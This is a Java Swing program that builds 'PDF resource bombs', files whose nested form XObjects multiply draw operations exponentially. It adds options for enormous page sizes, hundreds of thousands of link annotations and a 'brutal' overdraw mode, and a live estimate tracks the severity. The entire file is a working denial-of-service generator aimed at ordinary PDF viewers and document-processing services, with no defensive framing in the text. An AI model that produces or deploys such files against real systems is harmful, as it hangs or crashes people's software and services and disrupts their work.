// PdfBombGui.java
// build: javac PdfBombGui.java
// run:   java PdfBombGui

import javax.swing.*;
import javax.swing.border.EmptyBorder;
import javax.swing.event.ChangeListener;
import java.awt.BorderLayout;
import java.awt.Dimension;
import java.awt.FlowLayout;
import java.awt.GridBagConstraints;
import java.awt.GridBagLayout;
import java.awt.Insets;
import java.io.ByteArrayOutputStream;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.util.ArrayList;
import java.util.Locale;
import java.util.Random;

public class PdfBombGui {

    static final int TYPE_OVERDRAW = 0;   // scale 1, near-identical full-page stamps
    static final int TYPE_GRID     = 1;   // scale 1, copies spread across the page
    static final int TYPE_FRACTAL  = 2;   // scaled-down tiling, visually inspectable

    static final String[] SIZE_NAMES = {
            "A4 (595 x 842)", "Letter (612 x 792)", "A0 (2384 x 3370)",
            "Poster (10000 x 10000)", "Huge (1e6 x 1e6)",
            "Absurd (1e8 x 1e8)", "Custom"
    };
    static final int[][] SIZE_DIMS = {
            {595, 842}, {612, 792}, {2384, 3370}, {10000, 10000},
            {1000000, 1000000}, {100000000, 100000000}, {0, 0}
    };

    private final JSpinner depthSpinner   = new JSpinner(new SpinnerNumberModel(14, 1, 40, 1));
    private final JSpinner branchSpinner  = new JSpinner(new SpinnerNumberModel(4, 1, 16, 1));
    private final JSpinner pagesSpinner   = new JSpinner(new SpinnerNumberModel(1, 1, 500, 1));
    private final JSpinner annotsSpinner  = new JSpinner(new SpinnerNumberModel(0, 0, 500000, 1000));
    private final JSpinner widthSpinner   = new JSpinner(new SpinnerNumberModel(595, 1, 2000000000, 100));
    private final JSpinner heightSpinner  = new JSpinner(new SpinnerNumberModel(842, 1, 2000000000, 100));
    private final JComboBox<String> sizeCombo = new JComboBox<>(SIZE_NAMES);
    private final JComboBox<String> typeCombo =
            new JComboBox<>(new String[]{"Overdraw (brutal)", "Tiled grid", "Fractal (visible)"});
    private final JCheckBox groupCheck    = new JCheckBox("Transparency group per form", true);
    private final JTextField outField     = new JTextField("bomb.pdf", 28);
    private final JLabel estimateLabel    = new JLabel(" ");
    private final JTextArea logArea       = new JTextArea(9, 56);
    private final JButton generateButton  = new JButton("Generate");

    public static void main(String[] args) {
        try { UIManager.setLookAndFeel(UIManager.getSystemLookAndFeelClassName()); }
        catch (Exception ignored) { }
        SwingUtilities.invokeLater(() -> new PdfBombGui().buildUi());
    }

    private void buildUi() {
        JPanel form = new JPanel(new GridBagLayout());
        form.setBorder(new EmptyBorder(12, 12, 12, 12));
        GridBagConstraints c = new GridBagConstraints();
        c.insets = new Insets(3, 4, 3, 4);
        c.anchor = GridBagConstraints.WEST;
        int row = 0;

        addRow(form, c, row++, "Nesting depth (L):", depthSpinner);
        addRow(form, c, row++, "Copies per level (B):", branchSpinner);
        addRow(form, c, row++, "Pages:", pagesSpinner);
        addRow(form, c, row++, "Annotations per page:", annotsSpinner);
        addRow(form, c, row++, "Page size:", sizeCombo);

        widthSpinner.setEnabled(false);
        heightSpinner.setEnabled(false);
        JPanel dims = new JPanel(new FlowLayout(FlowLayout.LEFT, 4, 0));
        dims.add(new JLabel("W:"));
        dims.add(widthSpinner);
        dims.add(new JLabel("H:"));
        dims.add(heightSpinner);
        addRow(form, c, row++, "Custom dims (pt):", dims);

        addRow(form, c, row++, "Bomb style:", typeCombo);
        addRow(form, c, row++, "", groupCheck);

        JPanel fileRow = new JPanel(new FlowLayout(FlowLayout.LEFT, 4, 0));
        fileRow.add(outField);
        JButton browse = new JButton("Browse...");
        browse.addActionListener(e -> chooseFile());
        fileRow.add(browse);
        addRow(form, c, row++, "Output file:", fileRow);

        c.gridx = 0; c.gridy = row++; c.gridwidth = 2;
        estimateLabel.setFont(estimateLabel.getFont().deriveFont(java.awt.Font.BOLD));
        form.add(estimateLabel, c);

        c.gridy = row++;
        form.add(generateButton, c);

        logArea.setEditable(false);
        logArea.setFont(new java.awt.Font("Monospaced", java.awt.Font.PLAIN, 12));

        JFrame frame = new JFrame("PDF Resource Bomb Generator");
        frame.setDefaultCloseOperation(JFrame.EXIT_ON_CLOSE);
        frame.setLayout(new BorderLayout(0, 8));
        frame.add(form, BorderLayout.NORTH);
        frame.add(new JScrollPane(logArea), BorderLayout.CENTER);
        frame.pack();
        frame.setMinimumSize(new Dimension(640, 520));
        frame.setLocationRelativeTo(null);
        frame.setVisible(true);

        ChangeListener refresh = e -> updateEstimate();
        depthSpinner.addChangeListener(refresh);
        branchSpinner.addChangeListener(refresh);
        pagesSpinner.addChangeListener(refresh);
        annotsSpinner.addChangeListener(refresh);
        sizeCombo.addActionListener(e -> {
            int idx = sizeCombo.getSelectedIndex();
            boolean custom = idx == SIZE_NAMES.length - 1;
            widthSpinner.setEnabled(custom);
            heightSpinner.setEnabled(custom);
            if (!custom) {
                widthSpinner.setValue(SIZE_DIMS[idx][0]);
                heightSpinner.setValue(SIZE_DIMS[idx][1]);
            }
            updateEstimate();
        });
        typeCombo.addActionListener(e -> updateEstimate());
        generateButton.addActionListener(e -> generate());
        updateEstimate();
    }

    private void addRow(JPanel p, GridBagConstraints c, int row, String label, java.awt.Component comp) {
        c.gridx = 0; c.gridy = row; c.gridwidth = 1;
        p.add(new JLabel(label), c);
        c.gridx = 1;
        p.add(comp, c);
    }

    private void chooseFile() {
        JFileChooser fc = new JFileChooser();
        fc.setSelectedFile(new java.io.File("bomb.pdf"));
        if (fc.showSaveDialog(null) == JFileChooser.APPROVE_OPTION)
            outField.setText(fc.getSelectedFile().getAbsolutePath());
    }

    private void updateEstimate() {
        int L = (Integer) depthSpinner.getValue();
        int B = (Integer) branchSpinner.getValue();
        int P = (Integer) pagesSpinner.getValue();
        int A = (Integer) annotsSpinner.getValue();
        double ops = Math.pow(B, L) * P;
        double bytes = P * 90.0 + (double) L * B * 45.0 + (double) P * A * 80.0 + 4096;

        String opText = ops < 1e7 ? String.format(Locale.ROOT, "%,.0f", ops)
                                  : String.format(Locale.ROOT, "%.3g", ops);
        estimateLabel.setText(String.format(Locale.ROOT,
                "draw ops: %s   |   estimated file: %s", opText, human(bytes)));

        java.awt.Color col;
        if (ops < 1e7)       col = new java.awt.Color(0x1B, 0x7A, 0x2E);
        else if (ops < 1e9)  col = new java.awt.Color(0xB8, 0x6A, 0x00);
        else if (ops < 1e12) col = new java.awt.Color(0xC0, 0x1F, 0x1F);
        else                 col = new java.awt.Color(0x7A, 0x00, 0x00);
        estimateLabel.setForeground(col);
    }

    private static String human(double b) {
        if (b < 1024) return String.format(Locale.ROOT, "%.0f B", b);
        if (b < 1024 * 1024) return String.format(Locale.ROOT, "%.1f KB", b / 1024);
        if (b < 1024.0 * 1024 * 1024) return String.format(Locale.ROOT, "%.1f MB", b / (1024 * 1024));
        return String.format(Locale.ROOT, "%.2f GB", b / (1024.0 * 1024 * 1024));
    }

    private void generate() {
        String target = outField.getText().trim();
        if (target.isEmpty()) { log("Pick an output file first."); return; }

        Params p = new Params();
        p.depth   = (Integer) depthSpinner.getValue();
        p.branch  = (Integer) branchSpinner.getValue();
        p.pages   = (Integer) pagesSpinner.getValue();
        p.annots  = (Integer) annotsSpinner.getValue();
        p.width   = (Integer) widthSpinner.getValue();
        p.height  = (Integer) heightSpinner.getValue();
        p.type    = typeCombo.getSelectedIndex();
        p.group   = groupCheck.isSelected();
        p.outFile = target;

        generateButton.setEnabled(false);
        log("building... depth=" + p.depth + " branch=" + p.branch
                + " pages=" + p.pages + " annots=" + p.annots
                + " media=" + p.width + "x" + p.height);

        new Thread(() -> {
            try {
                byte[] data = new PdfBombBuilder(p).build();
                Path path = Paths.get(p.outFile).toAbsolutePath();
                Files.write(path, data);
                log("wrote " + data.length + " bytes -> " + path);
            } catch (Throwable t) {
                log("ERROR: " + t);
            } finally {
                SwingUtilities.invokeLater(() -> generateButton.setEnabled(true));
            }
        }, "pdf-bomb-worker").start();
    }

    private void log(String msg) {
        SwingUtilities.invokeLater(() -> {
            logArea.append(msg + "\n");
            logArea.setCaretPosition(logArea.getDocument().getLength());
        });
    }

    // ------------------------------------------------------------------

    static final class Params {
        int depth, branch, pages, annots, width, height, type;
        boolean group;
        String outFile;
    }

    static final class PdfBombBuilder {
        private final Params p;
        private final ByteArrayOutputStream out = new ByteArrayOutputStream(1 << 20);
        private final ArrayList<Long> offsets = new ArrayList<>();
        private final Random rnd = new Random(0xB0B);
        private long len = 0;

        PdfBombBuilder(Params p) { this.p = p; }

        private void w(String s) {
            byte[] b = s.getBytes(StandardCharsets.ISO_8859_1);
            out.write(b, 0, b.length);
            len += b.length;
        }

        private void wb(int... bytes) {
            for (int b : bytes) out.write(b);
            len += bytes.length;
        }

        private void reserve(int n) { while (offsets.size() <= n) offsets.add(-1L); }

        private void objBegin(int num) {
            reserve(num);
            offsets.set(num, len);
            w(num + " 0 obj\n");
        }

        byte[] build() {
            // header + binary marker comment
            wb(0x25, 0x50, 0x44, 0x46, 0x2D, 0x31, 0x2E, 0x37, 0x0A,
               0x25, 0xE2, 0xE3, 0xCF, 0xD3, 0x0A);

            int next = 1;
            int catalog = next++;
            int pagesObj = next++;
            int[] pageObj = new int[p.pages];
            int[] contentObj = new int[p.pages];
            for (int i = 0; i < p.pages; i++) { pageObj[i] = next++; contentObj[i] = next++; }
            int[] chain = new int[p.depth + 1];
            for (int i = 1; i <= p.depth; i++) chain[i] = next++;
            int total = next - 1;
            reserve(total);

            objBegin(catalog);
            w("<< /Type /Catalog /Pages " + pagesObj + " 0 R >>\nendobj\n");

            objBegin(pagesObj);
            w("<< /Type /Pages /Kids [");
            for (int i = 0; i < p.pages; i++) w(pageObj[i] + " 0 R ");
            w("] /Count " + p.pages + " >>\nendobj\n");

            for (int i = 0; i < p.pages; i++) {
                objBegin(pageObj[i]);
                w("<< /Type /Page /Parent " + pagesObj + " 0 R /MediaBox [0 0 "
                        + p.width + " " + p.height + "] /Resources << /XObject << /X"
                        + p.depth + " " + chain[p.depth] + " 0 R >> >> /Contents "
                        + contentObj[i] + " 0 R");
                if (p.annots > 0) {
                    w(" /Annots [");
                    for (int a = 0; a < p.annots; a++) {
                        double x = rnd.nextDouble() * Math.max(1, p.width - 20);
                        double y = rnd.nextDouble() * Math.max(1, p.height - 20);
                        w(String.format(Locale.ROOT,
                                "<< /Type /Annot /Subtype /Link /Rect [%.1f %.1f %.1f %.1f] "
                                        + "/Border [0 0 0] /A << /S /URI /URI (http://example.invalid/%d) >> >>",
                                x, y, x + 8, y + 8, a));
                    }
                    w("]");
                }
                w(" >>\nendobj\n");
            }

            for (int i = 0; i < p.pages; i++) {
                String body = "/X" + p.depth + " Do\n";
                objBegin(contentObj[i]);
                w("<< /Length " + body.length() + " >>\nstream\n" + body + "endstream\nendobj\n");
            }

            int g = (int) Math.ceil(Math.sqrt(p.branch));
            for (int i = 1; i <= p.depth; i++) {
                StringBuilder body = new StringBuilder();
                if (i == 1) {
                    body.append("0 0 ").append(p.width).append(' ').append(p.height).append(" re f\n");
                } else {
                    double cellW = (double) p.width / g;
                    double cellH = (double) p.height / g;
                    double scale = p.type == TYPE_FRACTAL ? 0.9 / g : 1.0;
                    for (int k = 0; k < p.branch; k++) {
                        int cx = k % g, cy = k / g;
                        double tx, ty;
                        if (p.type == TYPE_OVERDRAW) { tx = cx * 1000.0; ty = cy * 1000.0; }
                        else { tx = cx * cellW; ty = cy * cellH; }
                        if (p.type == TYPE_FRACTAL) {
                            body.append(String.format(Locale.ROOT, "q %.4f 0 0 %.4f %.2f %.2f cm /X%d Do Q\n",
                                    scale, scale, tx, ty, i - 1));
                        } else {
                            body.append(String.format(Locale.ROOT, "q 1 0 0 1 %.2f %.2f cm /X%d Do Q\n",
                                    tx, ty, i - 1));
                        }
                    }
                }
                String bodyStr = body.toString();
                objBegin(chain[i]);
                w("<< /Type /XObject /Subtype /Form /FormType 1 /BBox [0 0 "
                        + p.width + " " + p.height + "] ");
                if (p.group) w("/Group << /S /Transparency /CS /DeviceRGB >> ");
                if (i > 1) w("/Resources << /XObject << /X" + (i - 1) + " " + chain[i - 1] + " 0 R >> >> ");
                w("/Length " + bodyStr.length() + " >>\nstream\n" + bodyStr + "\nendstream\nendobj\n");
            }

            long xref = len;
            w("xref\n0 " + (total + 1) + "\n");
            w("0000000000 65535 f \n");
            for (int i = 1; i <= total; i++)
                w(String.format(Locale.ROOT, "%010d %05d n \n", offsets.get(i), 0));
            w("trailer\n<< /Size " + (total + 1) + " /Root " + catalog + " 0 R >>\nstartxref\n"
                    + xref + "\n%%EOF\n");

            return out.toByteArray();
        }
    }
}